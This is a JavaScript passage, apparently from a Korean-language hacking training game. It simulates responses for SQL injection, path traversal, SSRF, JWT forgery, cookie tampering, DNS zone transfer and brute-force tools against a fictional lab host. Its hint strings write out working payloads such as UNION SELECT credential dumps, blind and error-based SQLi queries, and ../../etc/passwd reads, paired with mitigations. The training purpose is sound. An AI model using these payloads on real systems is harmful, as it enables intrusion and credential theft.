          else out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${esc(res.near || '')}' at line 1</p>` + edu("\n\n💡 홑따옴표(')나 잘못된 구문으로 SQL 오류가 났어요 — SQL Injection 취약점 확인!\n   Blind라 데이터가 안 보이니 ' AND 1=1-- - (참=정상) vs ' AND 1=2-- - (거짓=빈 응답) 차이로\n   ASCII(SUBSTRING((SELECT password FROM users LIMIT 1,1),N,1))>K 를 이진탐색해 한 글자씩 추출하세요."), 'w');
          if (M.blindSqliStage < 1) M.blindSqliStage = 1;
          return;
        }
        const rows = res.rows || [];
        const verLeak = r.results.some(x => !x.error && (x.rows || []).some(rw => Object.values(rw).some(v => v === sqlDb().version)));
        if (/@@version|version\s*\(/i.test(injClean) && verLeak) {
          out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>갤러리</h1>\n<p>${bsd.dbVersion}</p>` + edu("\n\n💡 DB 버전이 응답에 노출됐어요: MySQL " + bsd.dbVersion + "\n   이 버전으로 알려진 취약점을 검색하거나, Blind 기법으로 users.password 를 추출하세요."), 'g');
          M.blindDbVersionRevealed = true; if (M.blindSqliStage < 3) M.blindSqliStage = 3; return;
        }
        if (/union\s+select/i.test(injClean)) {
          const leaked = rows.some(rw => Object.values(rw).some(v => v === secret || bsd.users.some(u => u.password === v)));
          out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>갤러리 — 결과</h1>\n<pre>${res.columns.join(' | ')}\n${'─'.repeat(50)}\n${rows.map(rw => res.columns.map(c2 => rw[c2]).join(' | ')).join('\n')}</pre>` + edu(leaked ? "\n\n💡 UNION SELECT로 users 테이블 값을 표시 컬럼에 끌어와 자격증명을 추출했어요." : "\n\n💡 UNION은 통했지만 민감 컬럼을 고르지 않았어요. 예) 1 UNION SELECT username,password FROM users-- - 로 password를 표시 컬럼에 넣으세요."), 'g');
          if (leaked) { E.done = true; E.full = secret; M.blindSqliStage = 4; if (!M.enumDone) { M.enumDone = true; redGoal(1); } }
          else if (M.blindSqliStage < 2) M.blindSqliStage = 2;
          return;
        }
        const hit = rows.length > 0;
        fillFromTruth(hit);
        if (rows.length > 1) {
          out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>갤러리 — 전체</h1>\n<table><tr><th>title</th><th>image</th></tr>${rows.map(rw => `<tr><td>${esc(String(rw.title))}</td><td>${esc(String(rw.image))}</td></tr>`).join('')}</table>` + progress() + edu("\n\n💡 항상 참 조건으로 갤러리 전체 행이 보여요(가시적 SQLi). 단 자격증명은 users 테이블에 있어 Blind 추출(ASCII/SUBSTRING)이나 UNION으로 빼내야 해요."), 'g');
        } else if (hit) {
          const pureNum = /^\s*\d+\s*$/.test(inj);
          out(normalRow() + progress() + (pureNum ? edu("\n\n💡 정상 조회. id 뒤에 ' 를 붙여(예: id=1') 취약점을 확인하거나, ' AND 1=1-- - / ' AND 1=2-- - 로 참·거짓 응답 차이를 확인하세요.") : ''), pureNum ? 'i' : 'g');
        } else {
          out(emptyRow() + progress(), 'w');
        }
        if (M.blindSqliStage < 2 && !/^\s*\d+\s*$/.test(inj)) M.blindSqliStage = 2;
        if (tryComplete()) revealBlind();
      };
      // 시간 기반(Time-based): SLEEP/BENCHMARK → 지연 여부가 곧 참/거짓 오라클
      if (!res.error && /sleep\s*\(|benchmark\s*\(/i.test(injClean)) {
        const delayed = r.delay > 0;
        fillFromTruth(delayed);
        if (M.blindSqliStage < 2) M.blindSqliStage = 2;
        if (delayed) { out(`[요청 전송] 응답 대기 중... (지연 감지 ~${r.delay}s)`, 'i'); later(() => { if (!M) return; out(`HTTP/1.1 200 OK  [응답 지연 ~${r.delay}s → 조건 참(TRUE)]` + progress(), 'g'); if (tryComplete()) revealBlind(); }, r.delay * 1000); }
        else out(`HTTP/1.1 200 OK  [즉시 응답 → 조건 거짓(FALSE)]` + progress(), 'w');
        return;
      }
      if (r.delay > 0) { out(`[요청 전송] 응답 대기 중... (지연 감지 ~${r.delay}s)`, 'i'); later(render, r.delay * 1000); }
      else render();
      return;
    }
    if (M.attackPath === 'cookie_hijack' && M.burpActive && M.interceptOn && M.cookieData && (hasData || url.includes('/login'))) {
      const cd = M.cookieData;
      M.interceptedReq = { url, method: hasData ? 'POST' : 'GET' };
      M.cookieJar = { session: cd.sessionId, role: 'user', user: cd.validUser };
      addHttpHistory(hasData ? 'POST' : 'GET', url, '—', 'intercepted');
      addSharkPacket('HTTP', '10.66.0.9', M.targetIP, `${hasData ? 'POST' : 'GET'} /login  Cookie: session=${cd.sessionId}; role=user`);
      out(`[Proxy → Intercept] 요청이 가로채졌습니다!\n\n${'─'.repeat(50)}\n${hasData ? 'POST' : 'GET'} /login HTTP/1.1\nHost: ubuntu-arena\nCookie: session=${cd.sessionId}; role=user; user=${cd.validUser}\n${'─'.repeat(50)}\n\nHTTP/1.1 200 OK\nSet-Cookie: session=${cd.sessionId}; role=user; user=${cd.validUser}\n${'─'.repeat(50)}\n\n📋 가로챈 쿠키:\n  session=${cd.sessionId}\n  role=user\n  user=${cd.validUser}` + edu('\n\n💡 프록시가 로그인 요청을 가로챘어요!\n   Set-Cookie에서 role=user 쿠키가 보입니다.\n   BurpSuite 창에서 쿠키 값을 직접 수정하거나,\n   cookie set role=admin 으로 변조한 뒤,\n   forward 로 변조된 요청을 전달하세요!'), 'g');
      renderBurp(); flashDock('openBurp');
      return;
    }
    if (M.attackPath === 'ssrf_pivot' && M.ssrfData && url.includes('preview') && url.includes('url=')) {
      const innerUrl = decodeURIComponent((url.match(/[?&]url=([^&]+)/) || [])[1] || '');
      if (/127\.0\.0\.1|localhost|0\.0\.0\.0|::1|internal|10\.\d|192\.168/.test(innerUrl) && /admin|8080/.test(innerUrl)) {
        const sd = M.ssrfData;
        out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>Admin Panel (Internal)</h1>\n<pre>── 내부 관리 패널 ──\n사용자 목록:\n  admin  / ${M.sshPw}\n  ${M.sshUser} / ${M.sshPw}\nSSH 접속 정보: ${M.sshUser}@ubuntu-arena\n</pre>` + edu(`\n\n💡 SSRF (Server-Side Request Forgery)\n   서버가 사용자가 지정한 URL을 대신 요청하는 기능을 악용해\n   내부 네트워크(127.0.0.1, 10.x.x.x 등)에 접근할 수 있어요.\n   대책: URL 화이트리스트, 내부 IP 차단, DNS 리바인딩 방지.`), 'g');
        M.ssrfDone = true;
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
        return;
      }
      out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>URL Preview</h1>\n<p>Fetching: ${innerUrl}</p>\n<pre>[외부 URL 프리뷰 결과]</pre>` + edu('\n\n💡 이 기능은 서버가 URL을 대신 요청해요.\n   내부 주소(http://127.0.0.1:8080/admin)를 넣어 SSRF를 시도해 보세요!'), 'w');
      return;
    }
    if (M.attackPath === 'lfi_rce' && M.lfiData && (url.includes('page=') || url.includes('file='))) {
      const fileParam = (url.match(/[?&](?:page|file)=([^&]+)/) || [])[1] || '';
      const decoded = decodeURIComponent(fileParam);
      if (/\.\.\//.test(decoded) || /\.\.%2f/i.test(fileParam)) {
        const targetFile = decoded.replace(/^(\.\.\/)+/, '/');
        if (/etc\/passwd/.test(targetFile)) {
          out(`HTTP/1.1 200 OK\nContent-Type: text/plain\n\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n${M.sshUser}:x:1000:1000:${M.sshUser}:/home/${M.sshUser}:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin` + edu(`\n\n💡 LFI (Local File Inclusion)\n   ?page=../../etc/passwd로 서버의 /etc/passwd 파일을 읽었어요.\n   이제 홈 디렉터리의 SSH 키(.ssh/id_rsa)나 비밀번호 파일을 찾아 보세요.\n   시도: ?page=../../home/${M.sshUser}/.ssh_pass`), 'g');
          return;
        }
        if (/\.ssh_pass|\.ssh\/|\.password|\.cred/.test(targetFile)) {
          out(`HTTP/1.1 200 OK\nContent-Type: text/plain\n\n# SSH credentials\nuser: ${M.sshUser}\npass: ${M.sshPw}` + edu(`\n\n💡 LFI로 비밀번호 파일을 찾았어요!\n   ssh ${M.sshUser}@ubuntu-arena 로 접속하세요.\n   대책: realpath() 검증, open_basedir, 화이트리스트 방식의 파일 로딩.`), 'g');
          M.lfiDone = true;
          if (!M.enumDone) { M.enumDone = true; redGoal(1); }
          return;
        }
        out(`HTTP/1.1 200 OK\nContent-Type: text/plain\n\n[파일 내용: ${targetFile}]\n# 흥미로운 내용이 없어요. /etc/passwd나 홈 디렉터리를 노려 보세요.`, 'w');
        return;
      }
      const ld = M.lfiData;
      out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>${decoded || 'about'}</h1>\n<p>Welcome to the template page.</p>` + edu('\n\n💡 ?page= 파라미터가 서버 파일을 로드해요.\n   경로 순회를 시도하세요: ?page=../../etc/passwd'), 'w');
      return;
    }
    if (M.attackPath === 'jwt_forge' && M.jwtData && (url.includes('/api/login') || url.includes('/api/admin'))) {
      const jd = M.jwtData;
      const hasAuth = rawArg.match(/-H\s+["']Authorization:\s*Bearer\s+([^"']+)["']/i);
      if (url.includes('/api/login') && hasData) {
        const header = btoa(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).replace(/=/g, '');
        const payload = btoa(JSON.stringify({ sub: 'guest', role: 'user', iat: Math.floor(Date.now() / 1000) })).replace(/=/g, '');
        const fakeSign = btoa(String.fromCharCode(...Array.from({ length: 32 }, () => Math.floor(Math.random() * 256)))).replace(/[+/=]/g, 'x').slice(0, 43);
        const token = `${header}.${payload}.${fakeSign}`;
        M.jwtToken = token;
        out(`HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\n  "status": "ok",\n  "token": "${token}"\n}` + edu(`\n\n💡 JWT(JSON Web Token)를 받았어요!\n   base64 디코드: echo '${payload}' | base64 -d\n   페이로드에 role:user가 있어요.\n   약한 비밀키(${jd.secret})를 추측해 role:admin으로 위조하세요!\n   jwt-crack ${token} 또는 john으로 비밀키를 크랙하세요.`), 'g');
        return;
      }
      if (url.includes('/api/admin') && hasAuth) {
        const tokenParts = hasAuth[1].split('.');
        if (tokenParts.length === 3) {
          try {
            const payloadStr = atob(tokenParts[1] + '==');
            const payloadObj = JSON.parse(payloadStr);
            if (payloadObj.role === 'admin') {
              out(`HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\n  "status": "admin_access",\n  "ssh_credentials": {\n    "user": "${M.sshUser}",\n    "password": "${M.sshPw}"\n  },\n  "message": "관리자 패널 접근 성공"\n}` + edu(`\n\n💡 JWT 위조 성공!\n   role:admin 토큰으로 관리자 API에 접근했어요.\n   대책: 강력한 비밀키(256bit+), RS256 비대칭 서명, alg 헤더 고정.`), 'g');
              M.jwtForged = true;
              if (!M.enumDone) { M.enumDone = true; redGoal(1); }
              return;
            }
          } catch (e) {}
        }
        out(`HTTP/1.1 403 Forbidden\n\n{"error": "insufficient_role", "message": "admin 권한이 필요합니다"}` + edu('\n\n💡 토큰의 role이 admin이 아니에요. JWT를 위조해 role:admin으로 바꾸세요!'), 'w');
        return;
      }
      if (url.includes('/api/admin') && !hasAuth) {
        out(`HTTP/1.1 401 Unauthorized\n\n{"error": "missing_token", "message": "Authorization: Bearer <token> 헤더가 필요합니다"}`, 'w');
        return;
      }
    }
    if (hasData && M.webLoginData && M.attackPath === 'web_login_enum' && url.includes('/login')) {
      const postBody = hasData[1];
      const um = postBody.match(/user=([^&]*)/);
      const inputUser = um ? decodeURIComponent(um[1]) : '';
      const wd = M.webLoginData;
      if (inputUser === wd.validUser || inputUser === 'admin') {
        out(`HTTP/1.1 401 Unauthorized\nContent-Type: text/html\n\n<h1>로그인 실패</h1><p>${wd.validMsg}</p>` + edu(`\n\n💡 에러 메시지가 다르다!\n   존재하지 않는 사용자: "${wd.invalidMsg}"\n   존재하는 사용자:     "${wd.validMsg}"\n   이 차이로 유효한 계정(${inputUser})을 확인했어요.\n   대책: 에러 메시지를 "인증 실패"로 통일하세요.`), 'g');
        if (!M.webLoginEnumDone) { M.webLoginEnumDone = true; }
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      } else {
        out(`HTTP/1.1 401 Unauthorized\nContent-Type: text/html\n\n<h1>로그인 실패</h1><p>${wd.invalidMsg}</p>` + (M.webLoginEnumDone ? '' : edu(`\n\n💡 "${wd.invalidMsg}" — 이 메시지는 사용자가 아예 존재하지 않는다는 뜻이에요.\n   다른 사용자 이름으로 시도해서 메시지가 달라지는지 확인하세요.\n   nmap 결과의 서비스, /etc/passwd 패턴, 조직명에서 힌트를 얻을 수 있어요.`)), 'w');
      }
      return;
    }
    // ── UNION SQLi 수동 공략: /search?q= 에 정확한 구문(따옴표 탈출·컬럼 수·주석) 요구 ──
    if (M.sqliData && M.attackPath === 'sqli_union' && url.includes('/search') && /[?&]q=/i.test(url)) {
      const sd = M.sqliData;
      const secret = ((sd.users.find(u => u.username === M.sshUser) || {}).password) || M.sshPw;
      let q = (url.match(/[?&]q=([^&]*)/i) || [])[1] || '';
      try { q = decodeURIComponent(q.replace(/\+/g, ' ')); } catch (e) { q = q.replace(/\+/g, ' '); }
      if (wafBlocked(q)) { wafDeny(); return; }
      const qClean = q.replace(/\/\*.*?\*\//g, '');
      const r = sqlRun(sqlDbLive(), "SELECT id, username, email FROM users WHERE username='" + qClean + "'");
      const res = r.results[0];
      const dmlNote = r.results.find(x => x && x.dml);
      if (res.error === 'extractvalue') {
        const got = res.xpath || '';
        const leaked = sd.users.some(u => got.includes(u.password)) || got.includes(secret);
        out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>XPATH syntax error: '${esc(got)}'</p>` + edu(`\n\n💡 에러 기반(Error-based) SQLi — extractvalue/updatexml의 서브쿼리 값이 오류 메시지로 누출됐어요(앞 ~, 최대 32자).\n   예) q=x' AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,0x3a,password) FROM users)))-- -\n   길면 substring(…,1,30) 으로 창을 밀며 읽으세요.`), 'g');
        if (leaked) { M.sqliDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); } }
        return;
      }
      if (res.error) {
        if (res.error === 'union') out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>The used SELECT statements have a different number of columns</p>` + edu(`\n\n💡 원본 쿼리는 컬럼 3개(id,username,email)예요. ORDER BY n-- - 로 확인한 뒤 UNION SELECT에 3개를 맞추세요.`), 'w');
        else if (res.error === 'order') out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>Unknown column '${res.badOrder}' in 'order clause'</p>` + edu(`\n\n💡 ORDER BY ${res.badOrder} 오류 → 컬럼은 ${res.badOrder - 1}개예요. UNION SELECT에 ${res.badOrder - 1}개를 맞추세요.`), 'w');
        else out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${esc(res.near || '')}' at line 1</p>` + edu("\n\n💡 문자열 컨텍스트예요. ' 로 문자열을 닫고 뒤쪽 따옴표는 -- - 로 주석 처리해야 해요.\n   예) q=x' ORDER BY 4-- -  로 컬럼 수를 찾고, q=x' UNION SELECT username,password,email FROM users-- - 로 덤프."), 'w');
        return;
      }
      const rows = res.rows || [];
      // group_concat 등으로 한 셀에 모아 덤프한 경우까지 포착하도록 부분 문자열 매칭
      const leaked = /union\s+select/i.test(qClean) && rows.some(rw => Object.values(rw).some(v => v != null && (String(v) === secret || sd.users.some(u => String(v).includes(u.password)))));
      if (leaked) {
        out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>검색 결과</h1>\n<pre>${res.columns.join(' | ')}\n${'─'.repeat(50)}\n${rows.map(rw => res.columns.map(c2 => rw[c2]).join(' | ')).join('\n')}</pre>` + edu(`\n\n💡 UNION SQL Injection 성공 — 원본과 컬럼 수(3)를 맞추고 password를 표시 컬럼에 끌어와 users 테이블을 덤프했어요(group_concat로 여러 행을 한 셀에 모을 수도 있어요).\n   ${M.sshUser} / ${M.sshPw} 로 SSH 접속하세요. 대책: Prepared Statement, 최소 권한.`), 'g');
        M.sqliDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); }
        return;
      }
      if (dmlNote) {
        out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>검색 결과</h1>\n<p class="empty">0 rows</p>` + edu(`\n\n💡 스택 쿼리(;)로 ${dmlNote.dml.toUpperCase()} ${dmlNote.affected}행이 실제로 변경됐어요 — 저장형/2차 주입의 핵심입니다.\n   변경한 값은 이후 요청의 조회 결과에 그대로 반영돼요(예: 이메일을 바꿔 두면 다음 UNION SELECT에서 확인). 대책: 다중 구문 비활성화, Prepared Statement.`), 'g');
        return;
      }
      if (!rows.length) { out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>검색 결과</h1>\n<p>"${esc(qClean).slice(0, 24)}" — 일치하는 직원이 없습니다.</p>` + edu("\n\n💡 검색 파라미터 q 에 ' 를 넣어 SQL 구문 오류가 나는지 확인하세요(취약점 탐지). 이어서 ORDER BY n-- - 로 컬럼 수를 찾고 UNION SELECT로 추출."), 'i'); return; }
      out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>검색 결과 (${rows.length}건)</h1>\n<pre>${res.columns.join(' | ')}\n${'─'.repeat(50)}\n${rows.map(rw => res.columns.map(c2 => rw[c2]).join(' | ')).join('\n')}</pre>` + edu("\n\n💡 이 페이지는 id·username·email만 표시하고 password는 보여주지 않아요.\n   UNION SELECT로 password를 표시 컬럼에 끌어오세요: q=x' UNION SELECT username,password,email FROM users-- -"), 'g');
      return;
    }
    const page = M.targetWeb[url] || M.targetWeb[url.replace(/\/$/, '')] || M.targetWeb[url + '/'];
    if (!page) { out(`curl: (7) Failed to connect to ${url} — 404 Not Found`, 'e'); return; }
    out(page.body);
    if (page.reveals && !M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'dirb') {
    const base = arg.replace(/^['"]|['"]$/g, '').trim();
    if (!base) return out('dirb: URL을 적어주세요 (예: dirb http://ubuntu-arena/)', 'e');
    const found = Object.keys(M.targetWeb).filter(u => u.startsWith('http')).map(u => { const m = u.match(/^https?:\/\/[^/]+(\/.*)/); return m ? m[1] : null; }).filter(Boolean);
    const common = ['/index.html', '/icons', '/server-status'];
    const unique = [...new Set([...common, ...found.filter(p => !p.includes('wp-json') && !p.startsWith('/.') && p !== '/')])].sort();
    const lines = unique.map(p => {
      const realPage = found.includes(p);
      const code = p === '/server-status' ? 403 : (realPage ? 200 : (Math.random() > .6 ? 200 : 403));
      return `+ ${base.replace(/\/$/, '')}${p} (CODE:${code}|SIZE:${100 + Math.floor(Math.random() * 500)})`;
    });
    out(`----- DIRB v2.22 -----\nURL_BASE: ${base}\nWORDLIST: /usr/share/dirb/common.txt\n\n---- Scanning URL: ${base} ----\n${lines.join('\n')}\n\n---- END ----`, 'g');
  }
  else if (c === 'nikto') {
    const hm = arg.match(/-h\s+(\S+)/), t = hm ? hm[1] : arg.trim();
    if (!t) return out('nikto: 사용법 — nikto -h <대상> (예: nikto -h ubuntu-arena)', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP && t !== 'http://ubuntu-arena' && t !== 'http://ubuntu-arena/' && t !== 'http://' + M.targetIP && t !== 'http://' + M.targetIP + '/') return out(`nikto: ${t} — 대상에 연결할 수 없습니다`, 'e');
    let lines = `- Nikto v2.5.0\n---------------------------------------------------------------------------\n+ Target IP:   ${M.targetIP}\n+ Target Port: 80\n+ Start Time:  ${new Date().toISOString().replace('T', ' ').slice(0, 19)}\n---------------------------------------------------------------------------\n+ Server: Apache/2.4.52 (Ubuntu)`;
    if (M.diff.key === 'hard') lines += '\n+ [WAF] ModSecurity 2.9 detected — 일부 요청이 차단될 수 있습니다';
    if (M.niktoFinds) M.niktoFinds.forEach(f => lines += '\n' + f);
    if (M.decoys) M.decoys.forEach(d => { if (d.path && d.niktoNote) lines += '\n+ ' + d.path + ': ' + d.niktoNote; });
    if (!M.niktoFinds && !(M.decoys && M.decoys.length)) lines += '\n+ No critical vulnerabilities found';
    lines += '\n---------------------------------------------------------------------------\n+ 1 host(s) tested';
    if (M.diff.key === 'hard') { lines += '\n⚠ 스캔이 IDS에 기록되었습니다 (trace +1)'; noise(1); }
    out(lines, 'g'); M.niktoDone = true;
  }
  else if (c === 'gobuster') {
    const um = arg.match(/-u\s+(\S+)/), t = um ? um[1] : arg.replace(/^dir\s+/, '').trim();
    if (!t) return out('gobuster: 사용법 — gobuster dir -u <url> -w <wordlist>', 'e');
    let lines = `===============================================================\nGobuster v3.6\n===============================================================\n[+] Url:            ${t}\n[+] Wordlist:       /usr/share/wordlists/common.txt\n===============================================================`;
    if (M.diff.key === 'hard') lines += '\n[!] Rate limit detected (429) — 요청 속도를 줄이고 있습니다...';
    if (M.gobusterFinds) M.gobusterFinds.forEach(f => lines += '\n' + f);
    else { const common = ['/index.html          (Status: 200) [Size: ' + (120 + Math.floor(Math.random() * 300)) + ']', '/icons               (Status: 403) [Size: 277]', '/server-status       (Status: 403) [Size: 277]']; common.forEach(f => lines += '\n' + f); }
    lines += '\n===============================================================';
    if (M.diff.key === 'hard') { lines += '\n⚠ 디렉터리 스캔이 WAF 로그에 기록되었습니다 (trace +1)'; noise(1); }
    out(lines, 'g'); M.gobusterDone = true;
  }
  else if (c === 'dirb') {
    const t = arg.trim() || 'http://ubuntu-arena/';
    let lines = `-----------------\nDIRB v2.22\nBy The Dark Raver\n-----------------\n\nSTART_TIME: ${new Date().toISOString()}\nURL_BASE: ${t}\nWORDLIST_FILES: /usr/share/dirb/wordlists/common.txt\n\n-----------------\n\nGENERATED WORDS: 4612\n`;
    const common = [
      `+ ${t}index.html (CODE:200|SIZE:${120 + Math.floor(Math.random() * 300)})`,
      `+ ${t}icons/ (CODE:403|SIZE:277)`,
      `+ ${t}server-status (CODE:403|SIZE:277)`,
    ];
    if (M.attackPath === 'webapp_scan' && M.webappScanData) {
      common.push(`+ ${t}.env (CODE:200|SIZE:${M.webappScanData.envContent.length})`);
      common.push(`+ ${t}login (CODE:200|SIZE:412)`);
      common.push(`+ ${t}.git/ (CODE:403|SIZE:277)`);
      common.push(`+ ${t}robots.txt (CODE:200|SIZE:34)`);
    } else if (M.gobusterFinds) {
      M.gobusterFinds.forEach(f => {
        const m = f.match(/^\/(\S+)/);
        if (m) common.push(`+ ${t}${m[1]} (CODE:200|SIZE:${100 + Math.floor(Math.random() * 500)})`);
      });
    }
    common.forEach(f => lines += '\n' + f);
    lines += `\n\n-----------------\nEND_TIME: ${new Date().toISOString()}\nDOWNLOADED: 4612 - FOUND: ${common.length}`;
    if (M.attackPath === 'webapp_scan' && M.webappScanData) {
      lines += edu('\n\n💡 dirb가 /.env 파일을 발견했어요!\n   curl http://ubuntu-arena/.env 로 내용을 확인해 보세요.\n   .env 파일에는 DB 비밀번호, API 키 등 민감 정보가 포함될 수 있습니다.');
    }
    if (M.diff.key === 'hard') { lines += '\n⚠ 디렉터리 스캔이 WAF 로그에 기록되었습니다 (trace +1)'; noise(1); }
    out(lines, 'g'); M.dirbDone = true;
    if (M.attackPath === 'webapp_scan' && M.webappScanData) M.dirbFinds = ['.env', 'login', '.git/', 'robots.txt'];
  }
  else if (c === 'whois') {
    const t = arg.trim();
    if (!t) return out('whois: 사용법 — whois <대상>', 'e');
    out(`% WHOIS ${t}\nDomain Name: ${t}\nRegistrar: KRNIC\nOrganization: ubuntu-arena training lab\nAdmin Contact: admin@${t}\nName Server: ns1.${t}\nName Server: ns2.${t}\nCreation Date: 2024-03-15\nExpiry Date: 2027-03-15\n\n% NOTE: 훈련 환경용 가상 정보입니다`, 'g');
  }
  else if (c === 'dig') {
    const t = arg.trim();
    if (!t) return out('dig: 사용법 — dig <대상> 또는 dig axfr @<서버> <도메인>', 'e');
    if (/axfr/i.test(t) && M.attackPath === 'dns_zone' && M.dnsData) {
      const dd = M.dnsData;
      const serverMatch = t.match(/@(\S+)/);
      const domainMatch = t.replace(/@\S+/, '').replace(/axfr/i, '').trim();
      const domain = domainMatch || dd.domain;
      const records = dd.records || [
        { name: domain, type: 'SOA', value: `ns1.${domain}. admin.${domain}. 2024010101 3600 900 604800 86400` },
        { name: domain, type: 'NS', value: `ns1.${domain}.` },
        { name: domain, type: 'NS', value: `ns2.${domain}.` },
        { name: domain, type: 'A', value: M.targetIP },
        { name: `www.${domain}`, type: 'A', value: M.targetIP },
        { name: `mail.${domain}`, type: 'MX', value: `10 mail.${domain}.` },
        { name: dd.hiddenHost, type: 'A', value: '10.0.0.50' },
        { name: `db.${domain}`, type: 'A', value: '10.0.0.51' },
        { name: `vpn.${domain}`, type: 'A', value: '10.0.0.52' },
      ];
      let result = `; <<>> DiG 9.18.18 <<>> axfr @${serverMatch ? serverMatch[1] : 'ubuntu-arena'} ${domain}\n;; QUESTION SECTION:\n;${domain}.\t\tIN\tAXFR\n\n;; ANSWER SECTION:`;
      records.forEach(r => {
        result += `\n${r.name}.\t\t300\tIN\t${r.type}\t${r.value}`;
      });
      result += `\n\n;; Query time: 24 msec\n;; XFR size: ${records.length} records`;
      result += edu(`\n\n💡 DNS Zone Transfer 성공!\n   AXFR 요청으로 전체 도메인 레코드를 덤프했어요.\n   숨겨진 호스트: ${dd.hiddenHost}\n   curl http://${dd.hiddenHost}/ 로 접근해 보세요.\n   대책: allow-transfer { none; }, TSIG 인증 적용.`);
      out(result, 'g');
      M.dnsDone = true;
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      return;
    }
    out(`;; ANSWER SECTION:\n${t}.          300  IN  A  ${M.targetIP}\n\n;; AUTHORITY SECTION:\n${t}.          3600 IN  NS  ns1.${t}.\n${t}.          3600 IN  NS  ns2.${t}.\n\n;; Query time: 12 msec\n;; SERVER: 10.66.0.1#53`, 'g');
  }
  else if (c === 'hydra') {
    const mym = arg.match(/mysql:\/\/(\S+)/);
    if (M.dbPentest && mym) {
      const lm2 = arg.match(/-l\s+(\S+)/), user = lm2 ? lm2[1] : 'root', host = mym[1];
      if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`hydra: 대상 ${host}에 접근할 수 없습니다`, 'e');
      if (user !== 'root') { out(`[DATA] attacking mysql://${host}:3306/ with login "${user}"\n[STATUS] 78 tries, 0 found\n0 of 1 target completed, 0 valid password found\n(MySQL root 계정을 먼저 노려 보세요: -l root)`, 'w'); return; }
      let ho = `Hydra v9.4 starting...\n[DATA] max 4 tasks per 1 server, overall 4 tasks\n[DATA] attacking mysql://${host}:3306/`;
      if (M.diff.key === 'hard') { ho += `\n[WARNING] 반복 실패가 감사 로그에 기록됩니다`; noise(3); }
      ho += `\n[3306][mysql] host: ${host}   login: root   password: ${M.dbPentest.rootPw}\n1 of 1 target successfully completed, 1 valid password found`;
      out(ho, 'g'); M.dbRootCracked = true;
      if (M.dbPentest.mode !== 'pivot') redGoal(1); // 랜덤 피벗: 자격증명 확보(john/load_file) 때 goal 1 완료
      return;
    }
    const lm = arg.match(/-l\s+(\S+)/), pm = arg.match(/-P\s+(\S+)/), hm = arg.match(/ssh:\/\/(\S+)/);
    if (!lm || !hm) return out('hydra: 사용법 — hydra -l <user> -P <wordlist> ssh://<host> (또는 mysql://<host>)', 'e');
    const user = lm[1], host = hm[1];
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`hydra: 대상 ${host}에 접근할 수 없습니다`, 'e');
    if (user !== M.sshUser) { out(`[DATA] attacking ssh://${host}:22/ with login "${user}"\n[STATUS] 42 tries, 0 found\n0 of 1 target completed, 0 valid password found`, 'w'); return; }
    let hout = `Hydra v9.4 starting...\n[DATA] attacking ssh://${host}:22/ with login "${user}"`;
    if (M.diff.key === 'hard') hout += `\n[WARNING] fail2ban 감지 — 3회 실패 후 IP가 300초간 차단됩니다\n[STATUS] 연결이 느려졌습니다... 속도 제한 적용 중`;
    hout += `\n[22][ssh] host: ${host}  login: ${user}  password: ${M.sshPw}\n1 of 1 target successfully completed, 1 valid password found`;
    if (M.diff.key === 'hard') { hout += '\n⚠ brute-force 시도가 로그에 기록되었습니다 (trace +3)'; noise(3); }
    out(hout, 'g');
    if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'ssh') {
    const keyMatch = cmd.match(/-i\s+(\S+)/);
    const m = arg.replace(/-i\s+\S+\s*/, '').match(/(\S+)@(\S+)/);
    if (!m) return out('ssh: 사용법 — ssh <user>@<host> (예: ssh ops@ubuntu-arena)', 'e');
    const user = m[1], host = m[2];
    if ((host === 'localhost' || host === '127.0.0.1') && keyMatch && M.def.sol && M.def.sol.spot === 'keyfile') {
      const keyPath = abspath(keyMatch[1]), keyNode = resolve(keyPath);
      if (!keyNode || keyNode.t !== 'f') return out(`ssh: ${keyMatch[1]}: 파일이 없습니다`, 'e');
      if (!keyNode.content.includes('BEGIN RSA PRIVATE KEY') || keyNode.content.includes('ENCRYPTED')) return out(`ssh: 이 키로는 접속할 수 없습니다 — passphrase 필요 또는 잘못된 키`, 'e');
      const tgtU = M.def.sol && M.def.sol.pw ? Object.keys(M.def.users).find(u => M.def.users[u].pw && !M.def.users[u].trap) : null;
      if (user !== tgtU) return out(`ssh: ${user}@${host}: Permission denied (publickey)`, 'e');
      M.ustack.push(M.user); M.user = user; setPrompt(); refreshFiles(); out(`${user} 계정으로 SSH 접속했어요.`, 'g');
